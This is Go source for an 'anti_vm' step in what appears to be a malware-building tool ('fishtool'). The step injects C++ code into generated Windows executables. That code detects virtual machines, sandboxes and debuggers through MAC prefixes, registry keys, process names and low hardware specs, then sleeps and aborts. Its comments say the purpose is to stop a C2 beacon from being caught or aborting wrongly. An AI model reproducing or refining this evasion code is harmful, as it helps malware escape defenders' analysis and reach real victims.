package anti_vm

import (
	"encoding/json"
	"fmt"

	"fishtool/internal/service/exebuild"
)

var Def exebuild.StepDefinition = exebuild.DefSpec{
	DefName:   "anti_vm",
	DefLabel:  "反虚拟机/沙箱",
	DefDesc:   "运行时检测虚拟机与沙箱环境，发现则延迟退出；包含反调试与沙箱逃逸",
	DefSchema: json.RawMessage(`{"type":"object","properties":{"sleep_sec":{"type":"integer","title":"沙箱延迟(秒)","description":"睡眠秒数以绕过沙箱超时，0 表示不睡眠，默认 30","default":30}}}`),
	NewStep: func(params json.RawMessage) (exebuild.Step, error) {
		var cfg struct {
			SleepSec int `json:"sleep_sec"`
		}
		if err := exebuild.UnmarshalStepParams("anti_vm", params, &cfg); err != nil {
			return nil, err
		}
		if cfg.SleepSec <= 0 {
			cfg.SleepSec = 30
		}
		return &step{sleepSec: min(cfg.SleepSec, 3600)}, nil
	},
}

type step struct {
	exebuild.BaseStep
	sleepSec int
}

func (*step) Name() string          { return "anti_vm" }
func (*step) Stage() exebuild.Stage { return exebuild.StageInject }
func (*step) Priority() int         { return -500 }
func (*step) Required() bool        { return true }
func (*step) Requires() []exebuild.InjectPoint {
	return []exebuild.InjectPoint{exebuild.InjectGlobals, exebuild.InjectFunctions, exebuild.InjectInit}
}
func (*step) TemplateContract() []string { return []string{"g_abort"} }

func (*step) Transform(exebuild.StepContext, exebuild.Artifact) (exebuild.Artifact, error) {
	return exebuild.Artifact{}, fmt.Errorf("anti_vm is a code-injection step, Transform should not be called")
}

func (s *step) Inject(exebuild.StepContext) (exebuild.Injection, error) {
	globals := fmt.Sprintf(`#ifdef _WIN32
#include <tlhelp32.h>
#endif
static bool g_is_sandbox = false;
static int g_anti_vm_sleep_sec = %d;`, s.sleepSec)

	functions := `
// ── Anti-VM / Sandbox detection ──────────────────────────────────────

#ifdef _WIN32

static bool detect_vm_by_mac() {
	// Only the adapter that actually carries traffic to the C2 server counts:
	// a physical host with VMware/VirtualBox installed has virtual adapters
	// (VMnet1/VMnet8, Host-Only) whose MACs fall in the VM ranges — scanning
	// every adapter false-positives on such hosts and silently aborts the
	// beacon before it ever reports.
	DWORD bestIf = 0;
	if (GetBestInterface(inet_addr(SERVER_IP.c_str()), &bestIf) != NO_ERROR) {
		return false;
	}

	ULONG outBufLen = 15000;
	PIP_ADAPTER_INFO pAdapterInfo = (PIP_ADAPTER_INFO)malloc(outBufLen);
	if (!pAdapterInfo) return false;

	if (GetAdaptersInfo(pAdapterInfo, &outBufLen) == ERROR_BUFFER_OVERFLOW) {
		free(pAdapterInfo);
		pAdapterInfo = (PIP_ADAPTER_INFO)malloc(outBufLen);
		if (!pAdapterInfo) return false;
	}

	bool detected = false;
	if (GetAdaptersInfo(pAdapterInfo, &outBufLen) == ERROR_SUCCESS) {
		PIP_ADAPTER_INFO p = pAdapterInfo;
		while (p) {
			if (p->Index != bestIf) { p = p->Next; continue; }
			// VMware MAC prefixes
			if (p->Address[0] == 0x00 && p->Address[1] == 0x50 && p->Address[2] == 0x56) { detected = true; break; }
			if (p->Address[0] == 0x00 && p->Address[1] == 0x0C && p->Address[2] == 0x29) { detected = true; break; }
			if (p->Address[0] == 0x00 && p->Address[1] == 0x05 && p->Address[2] == 0x69) { detected = true; break; }
			// VirtualBox
			if (p->Address[0] == 0x08 && p->Address[1] == 0x00 && p->Address[2] == 0x27) { detected = true; break; }
			p = p->Next;
		}
	}
	free(pAdapterInfo);
	return detected;
}

static bool detect_vm_by_registry() {
	// NOTE: "vmci" is deliberately NOT checked — VMware Workstation/Player
	// installs the VMCI driver service on the HOST as well, so its presence
	// does not imply a guest. The keys below exist only inside guests (VMware
	// Tools / VirtualBox Guest Additions / QEMU), and a bare VM without guest
	// tools has none of them either.
	HKEY hk;
	if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SYSTEM\\CurrentControlSet\\Services\\VMTools", 0, KEY_READ, &hk) == ERROR_SUCCESS) { RegCloseKey(hk); return true; }
	if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SYSTEM\\CurrentControlSet\\Services\\VBoxGuest", 0, KEY_READ, &hk) == ERROR_SUCCESS) { RegCloseKey(hk); return true; }
	if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SYSTEM\\CurrentControlSet\\Services\\VBoxSF", 0, KEY_READ, &hk) == ERROR_SUCCESS) { RegCloseKey(hk); return true; }
	if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SYSTEM\\CurrentControlSet\\Services\\qemupciserial", 0, KEY_READ, &hk) == ERROR_SUCCESS) { RegCloseKey(hk); return true; }
	return false;
}

static bool detect_vm_by_process() {
	HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	if (hSnap == INVALID_HANDLE_VALUE) return false;

	PROCESSENTRY32 pe;
	pe.dwSize = sizeof(PROCESSENTRY32);
	bool found = false;

	if (Process32First(hSnap, &pe)) {
		do {
			const char* names[] = {
				"vmtoolsd.exe", "VBoxService.exe", "VBoxTray.exe",
				"xenservice.exe", "qemu-ga.exe", "prl_tools.exe",
				NULL
			};
			for (int i = 0; names[i]; ++i) {
				if (stricmp(pe.szExeFile, names[i]) == 0) { found = true; break; }
			}
		} while (!found && Process32Next(hSnap, &pe));
	}
	CloseHandle(hSnap);
	return found;
}

static bool detect_sandbox_by_hardware() {
	MEMORYSTATUSEX msx;
	msx.dwLength = sizeof(msx);
	GlobalMemoryStatusEx(&msx);
	if (msx.ullTotalPhys < 2048ULL * 1024 * 1024) return true;

	SYSTEM_INFO si;
	GetSystemInfo(&si);
	if (si.dwNumberOfProcessors < 2) return true;

	return false;
}

static bool detect_debugger() {
	return IsDebuggerPresent() != 0;
}

static void anti_sandbox_sleep(int sec) {
	for (int i = 0; i < sec; ++i) {
		Sleep(1000);
	}
}

#endif
`

	initCode := `
#ifdef _WIN32
	bool vm_mac = detect_vm_by_mac();
	bool vm_reg = detect_vm_by_registry();
	bool vm_proc = detect_vm_by_process();
	bool sb_hw = detect_sandbox_by_hardware();
	bool dbg = detect_debugger();

	g_is_sandbox = vm_mac || vm_reg || vm_proc || sb_hw || dbg;

	if (g_is_sandbox) {
		if (g_anti_vm_sleep_sec > 0) {
			anti_sandbox_sleep(g_anti_vm_sleep_sec);
		}
		g_abort = true;
	}
#endif
`

	return exebuild.Injection{
		Code: map[exebuild.InjectPoint]string{
			exebuild.InjectGlobals:   globals,
			exebuild.InjectFunctions: functions,
			exebuild.InjectInit:      initCode,
		},
	}, nil
}

// RegisterInto registers this step definition into the given service.
func RegisterInto(svc *exebuild.Service) { svc.RegisterDefinition(Def) }
